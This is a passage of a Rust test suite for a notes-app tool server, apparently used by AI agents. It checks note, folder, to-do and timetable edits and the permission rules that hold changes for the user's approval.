    assert_eq!(words(&server.block("n1", "h")), "标题换了");

    // What it read is not what is there.
    let rev = server.ok("read_note", json!({ "id": "n1" })).await["rev"].clone();
    server.write("n1", "h", "又换了");
    let edits = json!([{ "do": "set", "block": "h", "markdown": "# 旧的" }]);
    let error = server.error("update_blocks", json!({ "id": "n1", "rev": rev, "why": "x", "edits": edits })).await;
    assert!(error.contains("changed since you read it"), "{error}");
}

#[tokio::test]
async fn its_own_until_someone_else_writes_in_it() {
    let server = Server::new(ask()).await;
    let made = server
        .ok("create_note", json!({ "notebook": "b1", "markdown": "# 清单\n\n- [ ] 一\n  - [x] 二", "why": "新的", "request_id": "one" }))
        .await;
    assert_eq!(made["status"], "applied");
    let id = text(&made["id"]).to_owned();
    // Sent twice, made once.
    let again = server
        .ok("create_note", json!({ "notebook": "b1", "markdown": "# 清单", "why": "新的", "request_id": "one" }))
        .await;
    assert_eq!(again["id"], made["id"]);
    let document = server.document(&id);
    assert_eq!(document.blocks.len(), 3);
    assert_eq!((&document.blocks[2]["type"], &document.blocks[2]["props"]["indent"]), (&json!("todo"), &json!(1)));
    assert_eq!(server.item(&id).props["notebookId"], "b1");

    let edit = |old: &str, new: &str| json!({ "id": id, "why": "x", "edits": [{ "old": old, "new": new }] });
    server.later(1000);
    assert_eq!(server.ok("edit_note", edit("清单", "清单一")).await["status"], "applied");
    server.later(1000);
    assert_eq!(server.ok("edit_note", edit("清单一", "清单二")).await["status"], "applied");
    server.later(1000);
    let block = text(&document.blocks[1]["id"]).to_owned();
    server.write(&id, &block, "我加的");
    assert_eq!(server.ok("edit_note", edit("清单二", "清单三")).await["status"], "pending");
    // Nor does it get it back with something else that it may do alone.
    server.grant(
        json!({ "preset": "ask", "rules": [{ "set": { "items.flags": "auto", "blocks.append": "auto" } }] }),
    );
    server.ok("update_notes", json!({ "ids": [id], "pinned": true, "why": "x" })).await;
    assert_eq!(server.ok("edit_note", edit("清单三", "清单四")).await["status"], "pending");
    server.later(10 * 60_000);
    assert_eq!(
        server.ok("append_to_note", json!({ "id": id, "markdown": "再一段", "why": "x" })).await["status"],
        "applied"
    );
    assert_eq!(server.ok("edit_note", edit("清单四", "清单五")).await["status"], "pending");
    // Without a folder it has to say which, where there are several; there is one.
    assert_eq!(server.ok("create_note", json!({ "markdown": "x", "why": "x" })).await["status"], "applied");
    server.error("create_note", json!({ "notebook": "nobody", "markdown": "x", "why": "x" })).await;
    server.error("create_note", json!({ "markdown": " \n ", "why": "x" })).await;
}

#[tokio::test]
async fn whole_documents_and_folders() {
    let server = Server::new(ask()).await;
    let moved = server.ok("trash_notes", json!({ "ids": ["n1", "n2"], "why": "重复" })).await;
    assert_eq!(moved["status"], "pending");
    let stored = server.requests().items.remove(0);
    assert_eq!((&stored.props["do"], &stored.props["items"]), (&json!("trash"), &json!(["n1", "n2"])));
    assert_eq!(server.item("n1").props.get("trashed"), None);
    server.decide(text(&moved["request"]), "answer", json!({ "accepted": false, "text": "不要删" }));
    let told = server.ok("get_requests", json!({ "request": moved["request"] })).await;
    assert_eq!(told["requests"][0]["status"], "decided");
    assert_eq!(told["requests"][0]["answer"]["text"], "不要删");
    assert_eq!(told["requests"][0]["titles"][0], "旅行计划 🧳");

    server.grant(free());
    let made = server.ok("create_notebook", json!({ "title": "工作", "why": "x" })).await;
    let folder = text(&made["notebook"]).to_owned();
    server.ok("move_notes", json!({ "ids": ["n1"], "notebook": folder, "why": "x" })).await;
    assert_eq!(server.item("n1").props["notebookId"], folder.as_str());
    server.ok("rename_notebook", json!({ "notebook": folder, "title": "公司", "why": "x" })).await;
    assert_eq!(server.item(&folder).props["name"], "公司");
    server.ok("update_notes", json!({ "ids": ["n1"], "pinned": true, "why": "x" })).await;
    assert_eq!(server.item("n1").props["pinned"], true);
    // Always a question, and none at all when something hidden is in it.
    assert_eq!(server.ok("delete_notebook", json!({ "notebook": folder, "why": "x" })).await["status"], "pending");
    server.grant(json!({ "preset": "free", "rules": [{ "in": { "items": ["n1"] }, "set": { "read": "no" } }] }));
    server.error("delete_notebook", json!({ "notebook": folder, "why": "x" })).await;
    // From where it is strict to where it is not: that is asked about.
    server.grant(json!({ "preset": "free", "rules": [{ "in": { "folders": ["b1"] }, "set": { "blocks.edit": "review" } }] }));
    let moved = server.ok("move_notes", json!({ "ids": ["n2"], "notebook": folder, "why": "x" })).await;
    assert_eq!(moved["status"], "pending");
}

#[tokio::test]
async fn into_a_folder_that_is_not_there_yet() {
    let server = Server::new(ask()).await;
    let new = json!({ "ids": ["n1", "n2"], "new_notebook": "旅行", "why": "归类", "request_id": "m1" });
    let moved = server.ok("move_notes", new.clone()).await;
    assert_eq!(moved["status"], "pending");
    // One thing to agree to, not two that wait for each other.
    server.ok("move_notes", new.clone()).await;
    let stored = server.requests().items;
    assert_eq!(stored.len(), 1);
    assert_eq!((&stored[0].props["do"], &stored[0].props["title"]), (&json!("move_to_new"), &json!("旅行")));
    let told = server.ok("get_requests", json!({})).await;
    assert_eq!(
        (&told["requests"][0]["do"], &told["requests"][0]["title"]),
        (&json!("move_to_new"), &json!("旅行"))
    );

    for wrong in [json!({}), json!({ "notebook": "b1", "new_notebook": "x" })] {
        let mut args = json!({ "ids": ["n1"], "why": "x" });
        args.as_object_mut().unwrap().extend(wrong.as_object().unwrap().clone());
        assert!(server.error("move_notes", args).await.contains("`new_notebook`"));
    }

    // One that did it in two steps is told how, also when it gives the title.
    let made = server.ok("create_notebook", json!({ "title": "菜谱", "why": "归类" })).await;
    assert!(text(&made["note"]).contains("`move_notes` with `new_notebook`"), "{made}");
    let error = server.error("move_notes", json!({ "ids": ["n1"], "notebook": "菜谱", "why": "x" })).await;
    assert!(error.contains("as `new_notebook`"), "{error}");

    server.grant(free());
    let done = server.ok("move_notes", new).await;
    assert_eq!(done["status"], "applied");
    let folder = text(&done["notebook"]).to_owned();
    assert_eq!(server.item(&folder).props["name"], "旅行");
    assert_eq!(server.item("n2").props["notebookId"], folder.as_str());
    // Out of sight of a key for one folder only: a person says so.
    server.grant(json!({ "preset": "free", "where": { "folders": [folder] } }));
    let out = server.ok("move_notes", json!({ "ids": ["n1"], "new_notebook": "别处", "why": "x" })).await;
    assert_eq!(out["status"], "pending");
    // What is strict about its content stays so.
    server.grant(
        json!({ "preset": "free", "rules": [{ "in": { "folders": [folder] }, "set": { "items.move": "no" } }] }),
    );
    server.error("move_notes", json!({ "ids": ["n1"], "new_notebook": "别处", "why": "x" })).await;
}

/// An application that only has documents, side by side.
#[tokio::test]
async fn without_folders() {
    let server = Server::called(ask(), Names { folder: None, ..NAMES }).await;
    let tools = server.client.list_all_tools().await.unwrap();
    assert_eq!(tools.len(), 40);
    for tool in &tools {
        let said = serde_json::to_string(tool).unwrap();
        for word in ["folder", "notebook"] {
            assert!(!said.contains(word), "{word} in {said}");
        }
    }
    // What an item has for a folder is nobody's business then.
    let list = server.ok("list_notes", json!({})).await;
    assert!(!list["notes"].as_array().unwrap().is_empty() && !list.to_string().contains("notebook"), "{list}");
    assert!(server.ok("count_notes", json!({ "by": "note" })).await["groups"].is_array());

    // Asked for, and then made, in no folder.
    let new = json!({ "markdown": "# 新的\n\n一句话", "why": "x", "request_id": "c1" });
    server.grant(json!({ "preset": "ask", "rules": [{ "set": { "items.create": "ask" } }] }));
    assert_eq!(server.ok("create_note", new.clone()).await["status"], "pending");
    let stored = &server.requests().items[0];
    assert!(stored.props["do"] == "create" && !stored.props.contains_key("folder"), "{:?}", stored.props);
    server.grant(free());
    let made = server.ok("create_note", new).await;
    assert_eq!((&made["status"], made.get("notebook")), (&json!("applied"), None));
    assert_eq!(server.item(text(&made["id"])).props["notebookId"], Value::Null);
    assert_eq!(server.ok("read_note", json!({ "id": made["id"] })).await["blocks"][1]["markdown"], "一句话");
    // The one for to-dos as well.
    let todos = server.ok("add_todos", json!({ "todos": [{ "text": "买票" }], "why": "x" })).await;
    assert_eq!(server.item(text(&todos["id"])).props["notebookId"], Value::Null);
}

#[tokio::test]
async fn versions_to_choose_from() {
    // A person chooses, also where the key may do it by itself.
    let server = Server::new(free()).await;
    let before = server.document("n1").blocks;
    let rev = server.ok("read_note", json!({ "id": "n1" })).await["rev"].clone();
    let offer = |versions: Value| json!({ "id": "n1", "rev": rev, "block": "h", "why": "你要几个标题", "versions": versions });
    let three = json!([
        { "name": "短", "markdown": "# 旅行 🧳" },
        { "name": "具体", "markdown": "# 五月的旅行计划 🧳", "why": "写明时间" },
        { "name": "轻松", "markdown": "# 出去玩 🧳" },
    ]);
    let said = server.ok("offer_versions", offer(three.clone())).await;
    assert_eq!(said["status"], "pending");
    let names =
        |changes: &Value| list(changes).iter().map(|it| text(&it["version"]).to_owned()).collect::<Vec<_>>();
    assert_eq!(names(&said["changes"]), ["短", "具体", "轻松"]);
    assert_eq!(server.document("n1").blocks, before);
    // As the editor knows them: all of the block as it is, each a group of its own.
    let request = server.requests().items.into_iter().find(|it| it.id == text(&said["request"])).unwrap();
    let changes = list(&request.props["changes"]).to_vec();
    assert_eq!(changes.len(), 3);
    for change in &changes {
        assert_eq!((&change["before"]["id"], &change["after"]["id"]), (&json!("h"), &json!("h")));
        assert_eq!(change["loose"], Value::Null);
    }
    assert_eq!((&changes[1]["option"], &changes[1]["why"]), (&json!("具体"), &json!("写明时间")));
    assert_ne!(changes[0]["group"], changes[1]["group"]);
    // Nobody chose yet: it is not what the note would be.
    let read = server.ok("read_note", json!({ "id": "n1", "view": "proposed" })).await;
    assert!(read.to_string().contains("旅行计划 🧳") && !read.to_string().contains("出去玩"));

    // Others for the same block come in their place.
    let two = json!([{ "name": "一", "markdown": "# 旅行一" }, { "name": "二", "markdown": "# 旅行二" }]);
    let again = server.ok("offer_versions", offer(two)).await;
    let waiting = server.ok("get_requests", json!({ "waiting": true })).await;
    assert_eq!(list(&waiting["requests"]).len(), 1);
    let id = text(&again["request"]);
    server.decide(id, "decisions", json!({ "v1": { "accepted": false }, "v2": { "accepted": true } }));
    let told = &server.ok("get_requests", json!({ "request": id })).await["requests"][0];
    assert_eq!(told["status"], "decided");
    let which: Vec<_> =
        list(&told["changes"]).iter().map(|it| (text(&it["version"]), text(&it["status"]))).collect();
    assert_eq!(which, [("一", "rejected"), ("二", "accepted")]);

    for (wrong, what) in [
        (json!([{ "name": "a", "markdown": "# 甲" }, { "name": "a", "markdown": "# 乙" }]), "name of its own"),
        (
            json!([{ "name": "a", "markdown": "# 甲" }, { "name": "b", "markdown": "# 乙\n\n丙" }]),
            "more than one block",
        ),
        (
            json!([{ "name": "a", "markdown": "# 甲" }, { "name": "b", "markdown": "# 旅行计划 🧳" }]),
            "says the same",
        ),
    ] {
        let error = server.error("offer_versions", offer(wrong)).await;
        assert!(error.contains(what), "{error}");
    }
}

#[tokio::test]
async fn versions_and_people() {
    let server = Server::new(ask()).await;
    let saved = server.ok("save_version", json!({ "id": "n1", "name": "改之前" })).await;
    let versions = server.ok("list_versions", json!({ "id": "n1" })).await;
    let first = &versions["versions"][0];
    assert_eq!(
        (&first["id"], &first["name"], &first["by"]),
        (&saved["version"], &json!("改之前"), &json!("生活助手"))
    );
    server.write("n1", "h", "改过的标题");
    server.write("n1", "p1", "改过的一段");
    let restored = server
        .ok(
            "restore_version",
            json!({ "id": "n1", "version": saved["version"], "blocks": ["h"], "why": "标题原来的好" }),
        )
        .await;
    assert_eq!(restored["status"], "pending");
    assert_eq!(list(&restored["changes"]).iter().map(|it| text(&it["block"])).collect::<Vec<_>>(), ["h"]);
    let whole =
        server.ok("restore_version", json!({ "id": "n1", "version": saved["version"], "why": "全部" })).await;
    assert_eq!(list(&whole["changes"]).len(), 2);

    let asked = server
        .ok(
            "ask_user",
            json!({ "question": "去几天？", "choices": ["三天", "五天"], "id": "n1", "request_id": "q" }),
        )
        .await;
    let again = server.ok("ask_user", json!({ "question": "去几天？", "request_id": "q" })).await;
    assert_eq!(asked["request"], again["request"]);
    // It comes when it is there, not before.
    let id = text(&asked["request"]).to_owned();
    let started = std::time::Instant::now();
    let wait = server.ok("get_requests", json!({ "request": id, "wait": true }));
    let answer = async {
        tokio::time::sleep(std::time::Duration::from_millis(1300)).await;
        server.decide(&id, "answer", json!({ "choices": ["五天"] }));
    };
    let (told, ()) = tokio::join!(wait, answer);
    assert_eq!(told["requests"][0]["answer"]["choices"][0], "五天");
    assert!((1200..10_000).contains(&started.elapsed().as_millis()));

    server.ok("request_access", json!({ "what": "工作的笔记", "why": "要一起整理" })).await;
}

#[tokio::test]
async fn who_may_not() {
    let server = Server::new(json!({ "preset": "read" })).await;
    let names =
        |tools: Vec<rmcp::model::Tool>| tools.into_iter().map(|it| it.name.to_string()).collect::<Vec<_>>();
    assert_eq!(names(server.client.list_all_tools().await.unwrap()).len(), 17);
    server.grant(ask());
    let tools = server.client.list_all_tools().await.unwrap();
    // The words of the application, everywhere: clients may drop a field that is
    // not there, and say nothing.
    for tool in &tools {
        let said = serde_json::to_string(tool).unwrap();
        for inner in ["folder", "document"] {
            assert!(!said.contains(inner), "{inner} in {said}");
        }
    }
    let all = names(tools);
    assert!(all.len() == 45 && all.contains(&"edit_note".into()), "{all:?}");

    server.grant(json!({ "preset": "ask", "limits": { "pending": 1, "writesPerDay": 2 } }));
    let edit = |id: &str, old: &str| json!({ "id": id, "why": "x", "edits": [{ "old": old, "new": "x" }] });
    server.ok("edit_note", edit("n1", "旅行")).await;
    let error = server.error("edit_note", edit("n2", "画")).await;
    assert!(error.contains("wait for the user"), "{error}");
    server.grant(json!({ "preset": "ask", "limits": { "writesPerDay": 1 } }));
    let error = server.error("append_to_note", json!({ "id": "n1", "markdown": "x", "why": "x" })).await;
    assert!(error.contains("times a day"), "{error}");

    // Hidden and not there are the same, for every tool that has an id.
    server.grant(json!({ "preset": "free", "rules": [{ "in": { "items": ["n1"] }, "set": { "read": "no" } }] }));
    for id in ["n1", "nobody"] {
        for (tool, more) in [
            ("edit_note", json!({ "edits": [{ "old": "旅行", "new": "x" }], "why": "x" })),
            ("append_to_note", json!({ "markdown": "x", "why": "x" })),
            ("save_version", json!({ "name": "x" })),
            ("restore_version", json!({ "version": "v1", "why": "x" })),
            ("ask_user", json!({ "question": "x" })),
            (
                "offer_versions",
                json!({ "rev": "x", "block": "h", "versions": [{ "name": "a", "markdown": "a" }, { "name": "b", "markdown": "b" }], "why": "x" }),
            ),
        ] {
            let mut args = more;
            args["id"] = id.into();
            assert_eq!(
                server.error(tool, args).await,
                "There is nothing with this id, or this key may not see it.",
                "{tool}"
            );
        }
        let error = server.error("trash_notes", json!({ "ids": [id], "why": "x" })).await;
        assert_eq!(error, "There is nothing with this id, or this key may not see it.");
    }
}

/* -------------------------------- timetables ----------------------------- */

#[tokio::test(flavor = "multi_thread")]
async fn a_timetable_is_filled_in_and_read() {
    let server = Server::new(json!({ "preset": "free" })).await;
    let made = server.ok("create_note", json!({ "notebook": "b1", "markdown": "# 这学期", "why": "x" })).await;
    let id = text(&made["id"]).to_owned();
    let math =
        json!({ "name": "高等数学", "times": [{ "day": 1, "from": 1, "to": 2, "odd": "even", "place": "A201" }] });
    let set = json!({ "id": id, "start": "2027-03-01", "courses": [math], "why": "x" });
    server.ok("set_timetable", set).await;
    let blocks = server.document(&id).blocks;
    assert_eq!(blocks[1]["type"], "timetable");
    // Of all notes, without saying which.
    let on = |day: &str| json!({ "day": day, "today": "2027-03-08" });
    let read = server.ok("read_timetable", on("2027-03-08")).await;
    let [table] = &list(&read["found"])[..] else { panic!("{read}") };
    assert_eq!((text(&table["id"]), text(&table["title"]), &table["week"]), (&*id, "这学期", &json!(2)));
    assert_eq!(table["block"], blocks[1]["id"]);
    assert_eq!(
        (&table["lessons"][0]["name"], &table["lessons"][0]["time"]),
        (&json!("高等数学"), &json!("08:00-09:40"))
    );
    let read = server.ok("read_timetable", on("2027-03-01")).await;
    assert_eq!(read["found"][0]["lessons"], json!([]));

    let add = |day: u8| json!({ "id": id, "add": [{ "name": "英语", "times": [{ "day": day, "from": 2 }] }], "why": "x" });
    assert!(server.error("update_timetable", add(1)).await.contains("same time as"));
    server.ok("update_timetable", add(2)).await;
    let courses = &server.document(&id).blocks[1]["props"]["courses"];
    assert_eq!((list(courses).len(), &courses[1]["id"]), (2, &json!("c2")));
    // In a note of the user it is the user who decides.
    server.grant(ask());
    let new =
        json!({ "id": "n1", "courses": [{ "name": "体育", "times": [{ "day": 5, "from": 1 }] }], "why": "x" });
    assert_eq!(server.ok("set_timetable", new).await["status"], "pending");
    assert!(server.document("n1").blocks.iter().all(|it| it["type"] != "timetable"));
}

/* ---------------------------------- to-dos ------------------------------- */

const TODAY: &str = "2027-01-15";

#[tokio::test(flavor = "multi_thread")]
async fn todos_have_dates_and_lists() {
    let server = Server::new(json!({ "preset": "free" })).await;
    let markdown = "- [ ] 浇花 📅 2027-01-15 ⏫\n- [ ] 交报告 ⏰ 2027-01-20 09:30 📅 2027-01-20\n  - [x] 写提纲\n  - [ ] 校对\n- [ ] 哪天都行\n- [x] 做完了";
    let made = server
        .ok("create_note", json!({ "notebook": "b1", "markdown": format!("# 事情\n\n{markdown}"), "why": "x" }))
        .await;
    let id = text(&made["id"]).to_owned();
    // What was written as words are facts, and come back as the same words.
    let blocks = server.document(&id).blocks;
    assert_eq!((&blocks[1]["props"]["due"], &blocks[1]["props"]["important"]), (&json!(TODAY), &json!(true)));
    assert_eq!(words(&blocks[1]), "浇花");
    let read = server.ok("read_note", json!({ "id": id })).await;
    let whole: Vec<&str> = list(&read["blocks"]).iter().map(|it| text(&it["markdown"])).collect();
    assert!(whole[2].contains("交报告 ⏰ 2027-01-20 09:30 📅 2027-01-20"), "{whole:?}");

    let names =
        |said: &Value| list(&said["todos"]).iter().map(|it| text(&it["text"]).to_owned()).collect::<Vec<_>>();
    let here = |more: Value| {
        let mut args = json!({ "id": id, "today": TODAY });
        args.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
        args
    };
    let all = server.ok("list_todos", here(json!({}))).await;
    assert_eq!(names(&all), ["浇花", "交报告", "校对", "哪天都行"]);
    let report = &all["todos"][1];
    assert_eq!(report["steps"], json!({ "done": 1, "total": 2 }));
    assert_eq!(
        (text(&report["due"]), text(&report["time"]), text(&report["title"])),
        ("2027-01-20", "09:30", "事情")
    );
    assert_eq!(all["todos"][2]["parent"], report["todo"]);
    assert_eq!(names(&server.ok("list_todos", here(json!({ "view": "today" }))).await), ["浇花"]);
    assert_eq!(names(&server.ok("list_todos", here(json!({ "view": "planned" }))).await), ["浇花", "交报告"]);
    assert_eq!(names(&server.ok("list_todos", here(json!({ "view": "important" }))).await), ["浇花"]);
    assert_eq!(names(&server.ok("list_todos", here(json!({ "done": true }))).await), ["写提纲", "做完了"]);
    let part = server.ok("list_todos", here(json!({ "limit": 1, "offset": 1 }))).await;
    assert_eq!((names(&part), &part["total"], &part["next"]), (vec!["交报告".into()], &json!(4), &json!(2)));
    assert!(server.error("list_todos", json!({ "today": "tomorrow" })).await.contains("today"));

    // Left out by the user: only where it is asked for by its name.
    let everywhere = names(&server.ok("list_todos", json!({})).await);
    assert!(everywhere.contains(&"浇花".into()));
    server.set(&id, "noTodos", json!(true));
    assert!(!names(&server.ok("list_todos", json!({})).await).contains(&"浇花".into()));
    assert_eq!(names(&server.ok("list_todos", here(json!({}))).await).len(), 4);
    server.set(&id, "noTodos", json!(false));
    server.set("b1", "noTodos", json!(true));
    assert!(!names(&server.ok("list_todos", json!({})).await).contains(&"浇花".into()));
    assert!(names(&server.ok("list_todos", json!({ "notebook": "b1" })).await).contains(&"浇花".into()));
    // The one that new ones go into always is there.
    server.set(&id, "inbox", json!(true));
    assert!(names(&server.ok("list_todos", json!({})).await).contains(&"浇花".into()));
}

#[tokio::test(flavor = "multi_thread")]
async fn todos_are_added_where_they_are_kept() {
    let server = Server::new(ask()).await;
    let one = json!([{ "text": "订**票**", "due": TODAY, "time": "09:30", "important": true }]);
    // None is there yet: one is begun, for all agents and devices.
    let first = server.ok("add_todos", json!({ "todos": one, "why": "出门" })).await;
    assert_eq!(first["status"], "applied");
    let id = text(&first["id"]).to_owned();
    assert_eq!(server.item(&id).props["inbox"], true);
    let own = server.ok("get_requests", json!({ "done": true })).await;
    assert_eq!((&own["requests"][0]["status"], &own["requests"][0]["title"]), (&json!("done"), &json!("待办")));
    assert_eq!(list(&server.ok("get_requests", json!({})).await["requests"]).len(), 0);
    // What was understood, for a client that leaves out what it does not know.
    assert_eq!(first["todos"], json!([{ "text": "订**票**", "due": TODAY, "time": "09:30", "important": true }]));
    let blocks = server.document(&id).blocks;
    assert_eq!((words(&blocks[0]).as_str(), words(&blocks[1]).as_str(), blocks.len()), ("待办", "订票", 2));
    assert_eq!(
        blocks[1]["props"],
        json!({ "checked": false, "indent": 0, "due": TODAY, "time": "09:30", "important": true })
    );

    // A device writes in it, and at once there may be another: nothing that is there changes.
    server.edit(&id, NOW + 1000, |blocks| {
        blocks[1]["content"] = json!([{ "text": "订票", "marks": { "size": 20 } }]);
    });
    let more = json!({ "todos": [{ "text": "换钱" }, { "text": "带伞" }], "why": "出门", "request_id": "w1" });
    let second = server.ok("add_todos", more.clone()).await;
    assert_eq!((&second["status"], &second["id"]), (&json!("applied"), &json!(id)), "{second}");
    server.ok("add_todos", more).await;
    let blocks = server.document(&id).blocks;
    assert_eq!(blocks.iter().map(words).collect::<Vec<_>>(), ["待办", "订票", "换钱", "带伞"]);
    assert_eq!(blocks[3]["content"][0]["marks"]["size"], 20);

    // Another document is a matter of its content, and to tick one as well.
    let other = server.ok("add_todos", json!({ "id": "n1", "todos": [{ "text": "x" }], "why": "x" })).await;
    assert_eq!(other["status"], "pending");
    let tick = json!({ "id": id, "todos": [{ "todo": blocks[1]["id"], "checked": true }], "why": "x" });
    assert_eq!(server.ok("update_todos", tick).await["status"], "pending");

    for (wrong, what) in [
        // Not lost without a word.
        (json!({ "text": "x", "date": TODAY }), "can only have `due`, `important`, `text`, `time`"),
        (json!({ "text": "x", "due": "2027-02-30" }), "due"),
        (json!({ "text": "x", "due": TODAY, "time": "24:00" }), "time"),
        (json!({ "text": "x", "time": "09:30" }), "due"),
        (json!({ "text": "x\n\ny" }), "one line"),
        (json!({ "text": "  " }), "one line"),
    ] {
        let error = server.error("add_todos", json!({ "todos": [wrong], "why": "x" })).await;
        assert!(error.contains(what), "{what}: {error}");
    }
    // With several folders it has to say which: that is no question of what it may.
    let server = Server::new(free()).await;
    server.ok("create_notebook", json!({ "title": "工作", "why": "x" })).await;
    let error = server.error("add_todos", json!({ "todos": [{ "text": "x" }], "why": "x" })).await;
    assert!(error.contains("`notebook`"), "{error}");
    server.grant(json!({ "preset": "read" }));
    let left = server.client.list_all_tools().await.unwrap();
    let todos: Vec<_> = left.iter().map(|tool| &*tool.name).filter(|name| name.contains("todos")).collect();
    assert_eq!(todos, ["list_todos"]);
}

#[tokio::test(flavor = "multi_thread")]
async fn todos_are_changed_and_deleted() {
    let server = Server::new(json!({ "preset": "free" })).await;
    let markdown = "# 事情\n\n- [ ] 浇花 📅 2027-01-15\n- [ ] 搬家\n  - [ ] 打包\n    - [ ] 书\n- [ ] 留着\n\n完";
    let made = server.ok("create_note", json!({ "notebook": "b1", "markdown": markdown, "why": "x" })).await;
    let id = text(&made["id"]).to_owned();
    let blocks = server.document(&id).blocks;
    let of = |at: usize| blocks[at]["id"].clone();
    let todos = json!([
        { "todo": of(1), "checked": true, "due": "none", "important": true },
        { "todo": of(5), "text": "留着 📅 2027-02-01", "time": "08:00" },
    ]);
    server.ok("update_todos", json!({ "id": id, "todos": todos, "why": "x" })).await;
    let now = server.document(&id).blocks;
    assert_eq!(now[1]["props"], json!({ "checked": true, "indent": 0, "important": true }));
    assert_eq!(words(&now[1]), "浇花");
    assert_eq!(
        (words(&now[5]).as_str(), &now[5]["props"]["due"], &now[5]["props"]["time"]),
        ("留着", &json!("2027-02-01"), &json!("08:00"))
    );
    assert_eq!((&now[1]["id"], &now[5]["id"]), (&of(1), &of(5)));

    let error = server
        .error("update_todos", json!({ "id": id, "todos": [{ "todo": of(0), "checked": true }], "why": "x" }))
        .await;
    assert!(error.contains("not a to-do"), "{error}");
    // What is beneath it goes along, and may be named as well.
    server.ok("delete_todos", json!({ "id": id, "todos": [of(2), of(3)], "why": "x" })).await;
    let left: Vec<_> = server.document(&id).blocks.iter().map(words).collect();
    assert_eq!(left, ["事情", "浇花", "留着", "完"]);
}
